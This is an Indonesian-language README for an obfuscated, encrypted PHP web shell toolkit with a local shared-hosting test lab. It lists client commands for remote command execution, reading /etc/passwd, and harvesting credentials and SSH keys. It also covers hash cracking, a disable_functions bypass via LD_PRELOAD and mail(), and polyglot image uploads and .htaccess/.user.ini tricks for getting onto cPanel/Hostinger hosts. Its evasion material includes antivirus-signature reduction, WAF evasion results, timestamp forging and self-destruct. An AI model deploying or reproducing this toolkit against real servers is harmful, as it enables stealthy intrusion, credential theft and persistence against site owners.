# PHP implant v2 + lab keamanan shared hosting

Implant PHP ber-otentikasi dan terenkripsi, tanpa `eval`, tanpa nama fungsi
berisiko sebagai panggilan literal, plus lab yang mereproduksi profil PHP ala
shared hosting (Hostinger/cPanel) untuk menguji apa yang benar-benar tetap
bekerja. Semua uji berjalan di lab lokal.

## Build

```bash
python3 build.py                 # kunci acak + obfuscation
python3 build.py --key <hex64>    # pakai ulang kunci
python3 build.py --no-obf        # debug, apa adanya
```

Output: `decept.php`, varian ekstensi (`.phtml/.php5/.pht/.phar`), polyglot
`decept.jpg` (GIF89a) dan `decept.png` (PNG 1x1 valid), `loader.php`/`loader.phtml`
(stage-1 kecil), `loader.png`, `decept.key` (0600), `.htaccess`, `.user.ini`.

## Pakai

```bash
python client.py -u https://host/decept.php -k decept.key probe
python client.py -u https://host/decept.php -k decept.key exec "id; uname -a"
python client.py -u https://host/decept.php -k decept.key read /etc/passwd
python client.py -u https://host/decept.php -k decept.key write /tmp/x.php --data x.php
python client.py -u https://host/decept.php -k decept.key ls /var/www
python client.py -u https://host/decept.php -k decept.key find /var/www
python client.py -u https://host/decept.php -k decept.key ssh
python client.py -u https://host/decept.php -k decept.key port 127.0.0.1:3306
python client.py -u https://host/decept.php -k decept.key touch /tmp/x
python client.py -u https://host/decept.php -k decept.key destroy
python client.py -u https://host/decept.php -k decept.key bypass "id" --data bypass.so
python client.py -u https://host/decept.php -k decept.key --header probe   # lewat X-P/X-Q
python client.py -u https://host/decept.php -k decept.key --gif probe      # polyglot .jpg
```

## Protokol

Enkripsi + autentikasi dibangun hanya dari HMAC-SHA256 (tersedia di semua PHP,
tanpa openssl):

```
_p = b64url(nonce8 || ciphertext)      ciphertext = plain XOR keystream
_q = b64url(tag16)                     tag = HMAC(key, nonce || ciphertext)[:16]
keystream = HMAC(key, nonce || counter_be32) ...
window +-300 detik, hash_equals, kunci 32 byte (4 fragmen hex)
```

| op | fungsi |
|---|---|
| `p` | probe: uid, user, php, sapi, uname, cwd, self, disable_functions, open_basedir, vektor exec, dir writable, ekstensi |
| `e` | eksekusi (proc_open -> popen -> shell_exec -> system/passthru/exec, dinamis) |
| `r` / `w` / `a` / `l` | baca (dengan `offset:length`), tulis, append, daftar file |
| `f` | cari `.env`, `wp-config.php`, `config.php`, `.my.cnf`, kunci SSH, dsb. + baris kredensial |
| `s` | kumpulkan kunci SSH dan authorized_keys |
| `t` | tes port `host:port` (fsockopen) |
| `h` | crack hash: `password_verify` + md5/sha1 dengan wordlist di body |
| `i` | eksekusi lewat FFI (`FFI::cdef` -> `system`), kalau `ffi.enable` mengizinkan |
| `y` | sentuh mtime ke 2019 (anti-forensik) |
| `z` | self-destruct (`unlink(__FILE__)`) |
| `b` | bypass LD_PRELOAD + `mail()`: kirim `.so`, jalankan perintah di proses sendmail |

Respons tanpa cookie/header valid = 404 biasa. Flag `x` di payload mengenkripsi
respons dengan keystream turunan nonce yang sama; flag `q` menghapus shell
setelah respons terkirim.

## Staging (loader)

`loader.php` adalah stage-1 kecil dengan kanal yang sama:

```
w <path> + data     tulis stage2
p <path>            include stage2 lalu exit (op "stage" di client)
z <path>            hapus
```

Alurnya: upload loader (kecil, lebih mudah lolos filter ukuran) -> `write`
implant ke direktori writable -> `stage` menjalankannya. Stage2 tidak perlu
ekstensi yang dieksekusi.

## Obfuscation dan skor deteksi

Token-level di `obfuscate.py` memakai `token_get_all` milik PHP sendiri
(sintaks dijamin valid oleh tokenizer yang sama dengan parser), lalu:

| Transformasi | Hasil per build |
|---|---|
| rename fungsi yang dideklarasikan | 12 |
| rename variabel lokal | 38 |
| panggilan `nama(` -> `("\x6e\x61") (` (string hex tetap callable) | 133 |
| literal string -> hex escape, dipecah bila > 24 byte | 167 |
| komentar dan whitespace dibuang | - |

Tambahan di template: anti-analysis (404 kalau jalan di bawah PHPUnit atau
debugger IDE), decoy function + cabang yang tidak pernah dieksekusi.

Tidak ada payload ter-encode + `eval`, jadi tidak ada signature
"encoded webshell" klasik.

```
signature klasik (eval, $_POST, system(, base64_decode(, ...)   1 -> 0
keyword sensitif literal (proc_open, mail, putenv, ...)        52 -> 0
```

Nol keyword dihitung dengan batas kata; `FilesystemIterator` tidak lagi
dihitung sebagai `system`. Konstanta `INPUT_*` juga hilang karena input dibaca
dari header mentah (`getallheaders`) lalu cookie di-parse sendiri.

Efek samping: file hasil build jauh lebih sulit dibaca (setiap literal dan
panggilan jadi hex), tapi tetap bisa di-debug dengan `--no-obf`.

## Hasil lab (`lab/run_lab.sh`)

Profil `hostinger.ini`: `disable_functions=exec,passthru,shell_exec,system,
proc_open,popen,pcntl_exec,...` + `open_basedir`.

```text
upload tier1 (ekstensi+content-type)   polyglot .jpg lolos, .php ditolak
upload tier2 (finfo+getimagesize)      polyglot lolos (GIF 1x1 valid)
upload tier3 (re-encode/strip php)     GAGAL - payload hancur
eksekusi polyglot via handler .jpg     jalan
probe                                 semua vektor exec false, mail+putenv true
kanal header X-P/X-Q                  jalan
respons gzip                          jalan
exec id                               [no-exec]
read/write/ls/find                    jalan penuh
read offset:length                    "cdef" dari "abcdefghij"
hash crack md5                        [found] letmein
ffi exec                              [ffi-fail] ffi.enable=preload (sesuai shared hosting)
bypass LD_PRELOAD + mail()             id dieksekusi -> uid=0(root)
profil paranoid (mail/putenv mati)     [no-bypass], tidak crash
loader write+include stage2           jalan (probe dari stage2)
respons terenkripsi                   jalan
append                                jalan
self-destruct                         file terhapus
```

Total 18 langkah PASS.

Lab memakai `php -S` + router yang meniru `AddHandler`, bukan Apache/LiteSpeed
asli.

## Referensi dan apa yang diambil

Riset dari shell publik (hanya teknik, bukan kode):

| Sumber | Teknik yang diambil | Yang ditolak |
|---|---|---|
| [p0wny-shell](https://github.com/flozz/p0wny-shell) | terminal/file manager satu file, respons base64 | tanpa auth, signature HTML besar |
| [weevely3](https://github.com/epinna/weevely3) | sesi ber-state, modul, kunci per-deployment | payload ter-obfuscate + eval |
| [b374k](https://github.com/b374k/b374k) | file manager, browser DB | ratusan KB aset, mudah dideteksi |
| [Chankro](https://github.com/TarlogicSecurity/Chankro) | LD_PRELOAD + `mail()` untuk eksekusi | hook `.so` statis (arsitektur harus cocok) |
| [tennc/webshell](https://github.com/tennc/webshell) | katalog teknik (c99/r57/wso/ani) | gaya "banyak fitur, banyak signature" |
| [yakpro-po](https://github.com/pk-fr/yakpro-po) | obfuscasi token: literal string, rename identifier | evaluasi payload runtime |

Prinsip yang dipegang: fitur sebanyak yang berguna, tapi tanpa `eval`, tanpa
password plaintext, dan tanpa aset HTML yang membuat file jadi besar.

## Deployment di cPanel/Hostinger

1. Cari upload yang menulis ke direktori yang dieksekusi (`public_html`,
   `wp-content/uploads` bila ada handler, subdomain docroot).
2. Urutan ekstensi: `.php` -> `.phtml` -> `.php5` -> `.pht` -> `.phar` ->
   `.jpg` + `.htaccess`.
3. Upload memeriksa isi: pakai polyglot `decept.jpg`, lalu `.htaccess` yang
   menambah handler PHP untuk ekstensi gambar.
4. `.htaccess` dilarang: `.user.ini` dengan `auto_prepend_file` (dibaca
   PHP-FPM tiap 5 menit).
5. Direktori non-executable: cari path lain (file manager cPanel, cron, endpoint
   aplikasi yang menulis ke docroot).
6. Hapus `decept.key` dari server, simpan lokal.

## disable_functions: apa yang tersisa

| Vektor | Syarat | Catatan |
|---|---|---|
| `proc_open`/`popen`/`shell_exec`/`system`/`passthru`/`exec` | salah satu tidak didaftar | probe melaporkan mana yang hidup |
| LD_PRELOAD + `mail()` | `mail`, `putenv` hidup, ada sendmail, arsitektur `.so` cocok | terbukti di lab |
| `imap_open()` | ekstensi imap ada dan tidak didaftar | jarang di shared |
| FFI | `ffi.enable=true` | jarang |
| ImageMagick delegate | `imagick` + policy longgar | bisa eksekusi |
| PHP-FPM socket | akses unix socket + FastCGI | butuh path socket |
| Cron / panel | kredensial panel | di luar implant |

Kalau `mail`/`putenv` juga mati, implant tetap bisa baca/tulis/cari kredensial -
biasanya cukup untuk naik ke langkah berikutnya.

## Validasi WAF nyata

Diuji di `shell-lab.franshaxor.web.id` (Cloudflare + WAF + managed ruleset +
PHP ketat): kontrol SQLi/XSS/LFI/UA diblokir 403, sedangkan probe, port scan,
find, dan upload polyglot lolos. Body tidak diperiksa di paket Free
(`http.request.body.raw` butuh WAF Advanced). Detail dan temuan cache CDN:
`docs/WAF-VALIDATION.md`.

## Detection notes

- Signature web shell klasik tidak cocok: tidak ada `eval`, `assert`,
  `base64_decode(...eval)`, atau `system($_GET)`.
- Yang bisa menangkap: AV/EDR perilaku (PHP memanggil `mail` lalu anaknya
  memuat `.so`), Imunify360/WAF yang melihat pola `putenv`+`LD_PRELOAD`, dan
  deteksi koneksi keluar.
- Pengurangan jejak: nama acak, tanpa komentar, hapus setelah dipakai, `y`
  untuk mtime, `z` untuk self-destruct.

## Struktur

```
decept.php.tpl      template implant
loader.php.tpl      template stage-1
common.php.inc      kanal bersama (crypto, input, 404)
obfuscate.py        obfuscator token-level (token_get_all)
build.py            generator + obfuscator + metrik deteksi
client.py           klien kanal HMAC-counter
bypass/ld.c         .so LD_PRELOAD (lepas LD_PRELOAD sebelum system -> bukan fork bomb)
lab/hostinger.ini   profil shared hosting
lab/paranoid.ini    profil paling ketat
lab/upload.php      upload 3 tingkat
lab/router.php      meniru AddHandler PHP untuk .jpg
lab/run_lab.sh      orkestrasi uji PASS/FAIL
```
